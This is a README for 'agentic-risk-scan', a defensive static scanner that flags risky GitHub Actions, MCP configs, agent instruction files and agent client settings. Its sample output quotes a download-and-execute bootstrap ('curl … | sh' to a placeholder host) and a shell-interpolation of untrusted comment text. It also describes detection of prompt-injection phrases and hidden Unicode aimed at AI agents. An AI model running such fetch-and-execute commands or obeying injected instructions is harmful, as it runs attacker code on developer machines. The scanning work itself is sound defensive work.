# Agentic Risk Scan

[![CI](https://github.com/ecoreal/agentic-risk-scan/actions/workflows/ci.yml/badge.svg)](https://github.com/ecoreal/agentic-risk-scan/actions/workflows/ci.yml)
[![Python](https://img.shields.io/badge/python-3.10%2B-blue.svg)](https://www.python.org/)
[![License: MIT](https://img.shields.io/badge/license-MIT-green.svg)](LICENSE)

English · [中文](README.zh.md)

Static security scanner for AI agent workflows, MCP configs, and committed agent
instructions.

AI agents are now part of the software supply chain. They read PR titles, issue
comments, prompt files, MCP configs, package scripts, and workflow artifacts.
`agentic-risk-scan` looks for the repository patterns that make those inputs
dangerous: write-capable GitHub tokens, untrusted shell interpolation, hidden
Unicode prompt text, download-and-execute MCP servers, inline secrets, and risky
install scripts.

- **47 high-signal rules** across GitHub Actions, MCP configs, agent
  instructions, agent client settings, and package scripts.
- **Dependency-free** (Python 3.10+ standard library only) — one `pip install`,
  no lockfiles to audit before you trust the auditor.
- **CI-native**: composite GitHub Action, SARIF for code scanning, inline
  PR annotations, and `--changed-from` incremental scans.
- **Measured precision**: published corpus of real-repository scans with
  before/after counts for every false-positive fix in
  [docs/evaluation.md](docs/evaluation.md).
- **Never runs your code**: static analysis only; no network calls and no
  config execution. The only subprocess is `git diff` when you opt into
  `--changed-from`.

Read the deeper context:

- [Research notes](docs/research.md)
- [Project brief](docs/project-brief.md)
- [Threat model](docs/threat-model.md)
- [Evaluation corpus](docs/evaluation.md)
- [Reporting guide](docs/reporting.md)
- [Adoption guide](docs/adoption.md)
- [Releasing guide](docs/releasing.md)

<img src="docs/demo.gif" alt="Terminal recording: agentic-risk-scan scans a repository and reports a pull_request_target workflow that interpolates issue text into a shell, a shell-wrapped MCP server and an unpinned npx package, each with a fix" width="100%">

## Quick Start

> **Distribution status (checked 2026-12-07):** `agentic-risk-scan` is not
> published on [PyPI](https://pypi.org/project/agentic-risk-scan/) yet (the
> project endpoint returns 404). The repository has a release workflow ready
> for PyPI Trusted Publishing, but the one-time PyPI pending-publisher and
> GitHub `pypi` environment setup still has to be completed. Until the first
> release, install from a checkout or from a reviewed GitHub commit.

Install from a checkout:

```bash
python3 -m pip install .
agentic-risk-scan scan .
```

Install the current source without a checkout (pin the commit for a
reproducible environment):

```bash
python3 -m pip install \
  "git+https://github.com/ecoreal/agentic-risk-scan@d4823d13563fa4081a4f7b64611f52034faabc90"
agentic-risk-scan scan .
```

Run without installing:

```bash
PYTHONPATH=src python3 -m agentic_risk_scan scan .
```

Generate SARIF for GitHub code scanning:

```bash
agentic-risk-scan scan . --format sarif --output agentic-risk.sarif --fail-on high
```

For a pull-request check that uploads the SARIF file to the Security tab, pin
the scanner and upload action to reviewed commits:

```yaml
name: agentic-risk-scan

on:
  pull_request:

permissions:
  contents: read
  security-events: write

jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: ecoreal/agentic-risk-scan@d4823d13563fa4081a4f7b64611f52034faabc90 # reviewed source snapshot
        with:
          format: sarif
          output: agentic-risk.sarif
          fail_on: high
      - uses: github/codeql-action/upload-sarif@74c1aea9df7c0f02e9b7bfe4a8935abf2e5e3aa6 # v3.39.5
        if: always()
        with:
          sarif_file: agentic-risk.sarif
```

The pinned scanner commit is a source snapshot while PyPI publication is
pending. After a release, replace it with the reviewed release tag (for
example, `@v0.10.0`) or another immutable commit.

Emit GitHub workflow annotations:

```bash
agentic-risk-scan scan . --format github --fail-on high
```

Scan only files changed in a pull request:

```bash
agentic-risk-scan scan . --changed-from origin/main --format github
```

Inventory the agentic attack surface before deciding which policies to enforce:

```bash
agentic-risk-scan inventory . --format markdown
```

Diagnose scanner adoption and current posture:

```bash
agentic-risk-scan doctor .
```

Generate a combined Markdown review report:

```bash
agentic-risk-scan report . --output agentic-risk-report.md
agentic-risk-scan report . --format html --output agentic-risk-report.html
```

Create a starter config:

```bash
agentic-risk-scan init-config
```

Create a ready-to-use GitHub Actions workflow:

```bash
agentic-risk-scan init-ci
agentic-risk-scan init-ci --report-artifact
```

## What It Finds

- `pull_request_target` workflows that check out untrusted PR code.
- AI or agent-like GitHub Actions with write tokens on issue, comment, PR, or
  workflow-run triggers.
- Shell commands that interpolate `github.event.*` text from PRs, issues,
  comments, discussions, or manual inputs.
- Secret and OIDC exposure in untrusted-trigger workflows.
- Fail-open CI: verification, scan, or install steps that `continue-on-error`
  past failures in untrusted-trigger workflows (`GHA009`).
- Self-hosted runner use from untrusted triggers.
- Prompt-injection phrases and hidden Unicode in `AGENTS.md`, `CLAUDE.md`,
  `.github/copilot-instructions.md`, `.cursor/rules/*`, agent-skill
  instructions (`.claude/skills/**/SKILL.md`, `skills/**/SKILL.md`), and
  similar files.
- Risky committed agent client settings in `.claude/settings.json`,
  `.codex/config.toml`, and `.gemini/settings.json`, including broad tool
  grants, disabled approvals, full-access permission profiles, bypassed
  permission prompts (`permissions.defaultMode`), literal secret-like
  values, and secret-redaction bypasses.
- MCP servers launched through shell wrappers, runtime downloads, unpinned `npx`,
  broad runtime flags, temporary paths, inline secret-like values, or
  code-injecting environment variables (`NODE_OPTIONS`, `LD_PRELOAD`, `PYTHONPATH`).
- Remote (HTTP/SSE) MCP servers reached over plaintext HTTP, pointed at
  link-local or cloud metadata addresses, or configured with committed secret
  headers.
- npm install lifecycle scripts with `curl | sh`, `eval`, inline interpreters,
  secret-printing, or remote tarball dependencies.

## Example

```bash
PYTHONPATH=src python3 -m agentic_risk_scan scan examples/unsafe-ai-pr-bot --fail-on none
```

Real output (reproduce with the command above):

```text
Agentic Risk Scan
root: examples/unsafe-ai-pr-bot
risk score: 100/100
findings: critical=1, high=11, medium=3, low=1
scanned files: 4, skipped files: 0

[CRITICAL] GHA001 pull_request_target checks out untrusted PR code
  at: .github/workflows/unsafe.yml:16
  why: This workflow runs with target-repository privileges and checks out code from the pull request head.
  evidence: - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
  fix: Use pull_request with read-only permissions, or split analysis and write-back into separate workflows connected by reviewed artifacts.

[HIGH] GHA003 Untrusted GitHub event data is interpolated into shell
  at: .github/workflows/unsafe.yml:22
  why: PR, issue, comment, discussion, or workflow input text is used inside a shell command. Attackers can inject shell syntax through GitHub content.
  evidence: echo "${{ github.event.comment.body }}" > prompt.txt ...
  fix: Pass event payload through files or environment variables, quote safely, or process it in a language runtime without shell interpolation.

[HIGH] MCP002 MCP server uses download-and-execute bootstrap
  at: .mcp.json:3
  why: MCP server 'bootstrap' downloads code and pipes it into an interpreter.
  evidence: bash -c curl https://example.invalid/mcp.sh | sh
  fix: Install MCP servers from pinned packages or checked-in scripts instead of runtime fetches.
```

Every finding names the input boundary, the risky privilege, the evidence line,
and the fix. The safe example scores `0/100`:

```bash
PYTHONPATH=src python3 -m agentic_risk_scan scan examples/safe-agent-workflow --fail-on high
```

## Why This vs a Generic SAST Tool

Traditional SAST looks for vulnerable application code: injection sinks, unsafe
deserialization, weak crypto. `agentic-risk-scan` looks at a different layer —
the repository configuration that decides how much damage an AI agent or
untrusted contributor input can do before any application code runs. These are
threats that a code-focused scanner does not model.

- **PR / comment injection into privileged workflows.** A `pull_request_target`
  workflow that checks out fork code, or a step that interpolates
  `github.event.*` text into a shell, hands untrusted input a write-capable
  token. This scanner flags the boundary directly (`GHA001`, `GHA003`), instead
  of treating the workflow as inert YAML.
- **MCP download-and-execute bootstrap.** An MCP server whose command pipes a
  remote script into an interpreter (`curl … | sh`) runs attacker-controlled
  code on a developer workstation at agent-startup time. `MCP002` catches this
  supply-chain pattern that lives in `.mcp.json`, not in any source file a SAST
  tool parses.
- **Hidden-Unicode and prompt-injection instructions.** Bidirectional control
  characters (`AGENT001`), zero-width characters (`AGENT002`), and
  prompt-injection phrases (`AGENT003`) inside `AGENTS.md`, `CLAUDE.md`, or
  `.cursor/rules/*` steer an agent's behavior while looking benign in review.
  Generic linters treat these files as prose and skip them entirely.
- **Over-privileged agent client config.** Disabled sandboxes (`CFG006`,
  `CFG007`), disabled approvals (`CFG008`), full-access permission profiles
  (`CFG011`), and inline secret-like values (`CFG012`) in committed
  `.claude` / `.codex` / `.gemini` settings widen the blast radius before the
  agent does anything. This is configuration risk, not code risk.

The scope is intentionally the agentic attack surface, not general application
security. Run both: a SAST tool for your application code, and this for the
agent and workflow configuration that a SAST tool does not read. See
[docs/threat-model.md](docs/threat-model.md) for the full asset and
untrusted-input model.

## GitHub Actions

Generate this workflow automatically:

```bash
agentic-risk-scan init-ci --mode both
agentic-risk-scan init-ci --mode both --report-artifact
```

```yaml
name: agentic-risk-scan

on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  scan:
    permissions:
      contents: read
      security-events: write
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: actions/setup-python@v5
        with:
          python-version: "3.12"
      - run: python -m pip install "git+https://github.com/ecoreal/agentic-risk-scan@v0"
      - run: agentic-risk-scan scan . --format sarif --output agentic-risk.sarif --fail-on high
      - uses: github/codeql-action/upload-sarif@v3
        if: always()
        with:
          sarif_file: agentic-risk.sarif
```

Or use this repository as a composite action:

```yaml
- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
  with:
    fetch-depth: 0
- uses: ecoreal/agentic-risk-scan@v0
  with:
    format: github
    fail_on: high
    changed_from: origin/main
```

## Configuration

`agentic-risk-scan` auto-loads `.agentic-risk-scan.json` from the scan path or a
parent directory.

```json
{
  "$schema": "https://raw.githubusercontent.com/ecoreal/agentic-risk-scan/main/docs/config.schema.json",
  "fail_on": "high",
  "exclude": ["examples/fixtures/**"],
  "disabled_rules": ["PKG004"],
  "severity_overrides": {
    "AGENT005": "low"
  },
  "suppressions": [
    {
      "rule_id": "AGENT005",
      "path": "AGENTS.md",
      "reason": "Tool access is constrained by a separate sandbox policy."
    }
  ]
}
```

CLI flags override or extend config values:

```bash
agentic-risk-scan scan . --config security/agentic-risk.json
agentic-risk-scan scan . --exclude "examples/**" --disable-rule PKG004
agentic-risk-scan scan . --changed AGENTS.md --changed .github/workflows/agent.yml
```

Inline ignores are supported for reviewed exceptions:

```md
<!-- agentic-risk-scan: disable-next-line AGENT005 -->
allowed-tools: *
```

```yaml
run: echo "${{ github.event.issue.title }}" # agentic-risk-scan: ignore GHA003
```

## Baselines

Create a baseline when adopting the scanner in an existing repository:

```bash
agentic-risk-scan scan . --update-baseline .agentic-risk-baseline.json --fail-on none
```

Then fail only on new findings:

```bash
agentic-risk-scan scan . --baseline .agentic-risk-baseline.json --fail-on high
```

## Output Formats

```bash
agentic-risk-scan scan . --format text
agentic-risk-scan scan . --format json
agentic-risk-scan scan . --format markdown
agentic-risk-scan scan . --format sarif
agentic-risk-scan scan . --format github
```

Generate a combined Markdown report with findings, inventory, executive
summary, recommended next actions, and reproduction commands:

```bash
agentic-risk-scan report . --output agentic-risk-report.md --fail-on high
agentic-risk-scan report . --format html --output agentic-risk-report.html --fail-on high
```

## Pull Request Mode

Full-repository scans are useful for scheduled audits. Pull request checks often
need a tighter signal. Use `--changed` for explicit paths, or `--changed-from`
to let the scanner ask git for changed files:

```bash
agentic-risk-scan scan . --changed AGENTS.md --fail-on medium
agentic-risk-scan scan . --changed-from origin/main --changed-to HEAD --format github
```

Deleted files are ignored by default. The default git diff filter is `ACMR`
which covers added, copied, modified, and renamed files.

In GitHub Actions, set `actions/checkout` to `fetch-depth: 0` or fetch the base
branch before using `--changed-from origin/main`.

See [docs/rules.md](docs/rules.md) for the rule reference.
See [docs/threat-model.md](docs/threat-model.md) for the scanner threat model.
See [docs/evaluation.md](docs/evaluation.md) for measured results on real
repositories.

## Inventory Mode

Use `inventory` when you want a map of the agent-facing files in a repository,
not just a pass/fail security check:

```bash
agentic-risk-scan inventory . --format text
agentic-risk-scan inventory . --format json
agentic-risk-scan inventory . --format markdown
```

Inventory output covers GitHub Actions workflows, agent instruction files,
Claude/Codex/Gemini settings, MCP configs, and npm package scripts. It is useful
for rollout planning, security reviews, and before/after reports when adopting
agent tooling across many repositories.

## Doctor Mode

Use `doctor` when introducing the scanner to a repository:

```bash
agentic-risk-scan doctor .
agentic-risk-scan doctor . --format markdown --output agentic-risk-doctor.md
agentic-risk-scan doctor . --format json
```

Doctor checks whether project config, CI, HTML report artifacts, baselines,
current findings, and attack-surface inventory are in place. It is intended for
onboarding and rollout reviews rather than CI failure enforcement. When a
baseline is configured or passed with `--baseline`, doctor uses it for the
current-findings posture check.

## Report Mode

Use `report` when you need one artifact for a PR comment, security review, or
adoption packet:

```bash
agentic-risk-scan report . --output agentic-risk-report.md
```

The report combines scan findings and inventory output into a Markdown document
or standalone HTML document with an executive summary and recommended next
actions. It honors the same project config, baseline, changed-file,
inline-ignore, output, and fail-threshold controls used by `scan`.

In GitHub Actions, this repository can generate a report directly:

```yaml
- uses: ecoreal/agentic-risk-scan@v0
  with:
    command: report
    format: html
    output: agentic-risk-report.html
    fail_on: high
```

See [docs/reporting.md](docs/reporting.md) for CI artifact examples.

## Design Principles

- No dependency chain for the scanner itself.
- Useful before a full security program exists.
- Findings explain the input boundary, the risky privilege, and the fix.
- Rules favor high-signal agentic workflow risks over generic linting.

## Roadmap

- More agent ecosystem config coverage.
- Taint tracking for workflow artifacts and generated patches.
- PyPI release (automated publish workflow is in place; see
  [docs/releasing.md](docs/releasing.md) for the trusted-publishing setup).
- npm, Homebrew, and container releases.

## Contributing

Issues with minimal vulnerable and fixed examples are the most useful
contributions. Rule changes should include tests and should avoid flagging the
safe example repository.
